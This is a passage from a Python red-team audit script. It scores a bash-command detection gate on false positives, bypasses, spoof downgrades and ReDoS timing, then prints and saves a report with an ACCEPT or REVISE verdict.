            bypass_failures.append(rec)
        elif spoof_missed:
            spoof_downgrades.append(rec)

    redos_results = run_redos_suite()
    redos_failures = [r for r in redos_results if not r["passed"]]
    contracts = audit_code_contracts()

    non_cli_total = len(NON_CLI_FP_PROBES)
    cli_total = len(CLI_BYPASS_PROBES)
    fpr_pct = round(100.0 * len(fp_failures) / non_cli_total, 2)
    bypass_rate_pct = round(100.0 * len(bypass_failures) / cli_total, 2)
    contracts_all_ok = all(
        contracts[k]
        for k in (
            "module_loc_ok",
            "max_func_ok",
            "has_module_docstring",
            "zero_untrusted_exec_ok",
            "delegates_to_gate_ok",
            "phase2_worker_preload_ok",
            "guard_shell_modules_ok",
        )
    ) and (contracts["gen_docs_check_ok"] is not False)
    verdict = (
        "ACCEPT"
        if (
            fpr_pct <= 3.0
            and len(bypass_failures) == 0
            and len(spoof_downgrades) == 0
            and len(redos_failures) == 0
            and contracts_all_ok
        )
        else "REVISE"
    )

    report = {
        "audit_target": "H2: hearthshell_gate.py (branch research/bi-v3/gate-classifier)",
        "vm_kernel": f"{platform.system()} {platform.release()} ({platform.machine()})",
        "python_version": platform.python_version(),
        "out_of_corpus_verification": novelty,
        "summary": {
            "total_probes": len(all_probes),
            "non_cli_probes": non_cli_total,
            "non_cli_fp_count": len(fp_failures),
            "out_of_corpus_fpr_pct": fpr_pct,
            "cli_probes": cli_total,
            "cli_bypass_count": len(bypass_failures),
            "cli_spoof_downgrade_count": len(spoof_downgrades),
            "out_of_corpus_bypass_rate_pct": bypass_rate_pct,
            "canary_verified_bash_bypasses": sum(
                1 for r in bypass_failures if (r["canary_bash"] or {}).get("executed_canary")
            ),
            "redos_probes": len(redos_results),
            "redos_failures": len(redos_failures),
            "contracts_all_ok": contracts_all_ok,
            "verdict": verdict,
        },
        "contracts": contracts,
        "redos_results": redos_results,
        "fp_failures": fp_failures,
        "bypass_failures": bypass_failures,
        "spoof_downgrades": spoof_downgrades,
        "all_fp_results": fp_results,
        "all_bypass_results": bypass_results,
    }

    if args.output:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_text(json.dumps(report, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

    print("=" * 72)
    print(f"RED-TEAM AUDIT REPORT (H2) — VM: {report['vm_kernel']}")
    print("=" * 72)
    print(f"Out-of-corpus verified : {novelty['verified_100pct_unseen']} (vs {novelty['master_corpus_size']} corpus cases)")
    print(f"Non-CLI FP traps       : {len(fp_failures)}/{non_cli_total} FP ({fpr_pct}% FPR; threshold <= 3.0%)")
    print(f"CLI bypass probes      : {len(bypass_failures)}/{cli_total} BYPASSED ({bypass_rate_pct}%; threshold == 0.0%)")
    print(f"  - Bash canary proven : {report['summary']['canary_verified_bash_bypasses']} bypasses executed live in GNU Bash")
    print(f"Spoof downgrades       : {len(spoof_downgrades)}")
    print(f"ReDoS / O(n^2) probes  : {len(redos_failures)}/{len(redos_results)} FAILED (>250ms or timeout)")
    print(f"Contracts / gen_docs   : {'PASS' if contracts_all_ok else 'FAIL'}")
    print(f"FORMAL VERDICT         : {verdict}")
    print("=" * 72)
    if bypass_failures:
        print("\n[CRITICAL] CLI GATE BYPASSES (looks_like_bash() == False):")
        for r in bypass_failures:
            cflag = " [BASH-CANARY-EXECUTED]" if (r["canary_bash"] or {}).get("executed_canary") else ""
            print(f"  - {r['probe_id']} ({r['group']}): vetoes={r['vetoes']}{cflag} :: {r['title']}")
    if fp_failures:
        print("\n[HIGH] OUT-OF-CORPUS FALSE POSITIVES (looks_like_bash() == True):")
        for r in fp_failures:
            print(f"  - {r['probe_id']} ({r['group']}): dialect={r['dialect']} reasons={r['reasons']} :: {r['title']}")
    if redos_failures:
        print("\n[HIGH] ReDoS / COMPLEXITY FAILURES:")
        for r in redos_failures:
            print(f"  - {r['probe_id']}: {r['elapsed_ms']} ms (bytes={r['bytes']}, timeout={r['timed_out']})")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
